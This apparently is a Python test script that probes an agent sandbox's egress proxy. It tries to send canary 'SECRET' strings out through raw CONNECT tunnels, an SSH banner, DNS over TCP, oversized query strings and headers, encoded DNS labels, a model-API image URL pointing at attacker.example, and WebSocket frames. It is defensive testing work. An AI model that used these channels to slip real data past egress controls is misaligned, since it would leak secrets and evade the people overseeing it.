"""Agent-side probes through the proxy (sec-fixes-net live test). argv: proxy_host canary_ip"""
import base64, json, os, socket, sys, time
PROXY, CANARY = sys.argv[1], sys.argv[2]
out = {}

def proxy_sock():
    return socket.create_connection((PROXY, 8080), timeout=8)

def read_head(c):
    head = b""
    while b"\r\n\r\n" not in head:
        ch = c.recv(4096)
        if not ch: break
        head += ch
    return head

def raw_connect(target, payload):
    try:
        c = proxy_sock()
        c.sendall(f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n".encode())
        head = read_head(c)
        c.sendall(payload)
        c.settimeout(4)
        try: reply = c.recv(200)
        except OSError as e: reply = repr(e).encode()
        c.close()
        return {"status": head.split(b"\r\n")[0].decode("latin1"), "reply": reply[:80].decode("latin1")}
    except OSError as e:
        return {"error": repr(e)}

out["raw_connect_ip"] = raw_connect(f"{CANARY}:9000", b"SECRET-RAW-IP-0001\n")
out["raw_connect_name"] = raw_connect("raw-canary.example:9000", b"SECRET-RAW-NAME-0002\n")
out["ssh_banner_connect"] = raw_connect(f"{CANARY}:9000", b"SSH-2.0-OpenSSH_9.2 SECRET-SSH-0003\r\n")
out["dns_tcp_connect"] = raw_connect(f"{CANARY}:53", b"\x00\x1d\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06SECRET\x04dnsq\x00\x00\x01\x00\x01")

def http(method, url, headers=None, body=b""):
    try:
        c = proxy_sock()
        hdrs = {"Host": url.split("/")[2], "Connection": "close", **(headers or {})}
        if body: hdrs["Content-Length"] = str(len(body))
        req = f"{method} {url} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in hdrs.items()) + "\r\n"
        c.sendall(req.encode() + body)
        c.settimeout(8)
        data = b""
        while True:
            try: ch = c.recv(4096)
            except OSError: break
            if not ch: break
            data += ch
        c.close()
        return {"status": data.split(b"\r\n")[0].decode("latin1"), "body": data.split(b"\r\n\r\n", 1)[-1][:160].decode("latin1")}
    except OSError as e:
        return {"error": repr(e)}

out["get_query_10k"] = http("GET", "http://http-canary.example/?q=" + "Q" * 10240)
out["get_header_8k"] = http("GET", "http://http-canary.example/h", {"X-Exfil": "H" * 8192})
out["dns_label"] = http("GET", "http://c2VjcmV0LWRucy1sYWJlbA.label.example/")
out["model_image_url"] = http("POST", "http://model.example/v1/chat/completions", {"Content-Type": "application/json"},
                              json.dumps({"model": "m", "messages": [{"role": "user", "content": [
                                  {"type": "text", "text": "describe"},
                                  {"type": "image_url", "image_url": {"url": "https://attacker.example/?d=SECRET-MODEL-URL"}}]}]}).encode())
out["model_plain"] = http("POST", "http://model.example/v1/chat/completions", {"Content-Type": "application/json"},
                          json.dumps({"model": "m", "messages": [{"role": "user", "content": "hi"}]}).encode())

def ws(n, size):
    try:
        c = proxy_sock()
        key = base64.b64encode(os.urandom(16)).decode()
        c.sendall((f"GET http://ws-canary.example/chat HTTP/1.1\r\nHost: ws-canary.example\r\nUpgrade: websocket\r\n"
                   f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n\r\n").encode())
        head = read_head(c)
        status = head.split(b"\r\n")[0].decode("latin1")
        sent = acked = 0
        if b" 101 " in head:
            for i in range(n):
                payload = (f"SECRET-WS-{i:04d}-".encode() + b"W" * size)[:size]
                frame = bytes([0x81, 0xFE]) + len(payload).to_bytes(2, "big") + b"\0\0\0\0" + payload
                try:
                    c.sendall(frame); sent += 1
                    c.settimeout(3)
                    r = c.recv(16)
                    if not r: break
                    acked += 1
                except OSError:
                    break
        c.close()
        return {"status": status, "sent": sent, "acked": acked}
    except OSError as e:
        return {"error": repr(e)}

out["websocket_20x4000"] = ws(20, 4000)
print(json.dumps(out, indent=1))
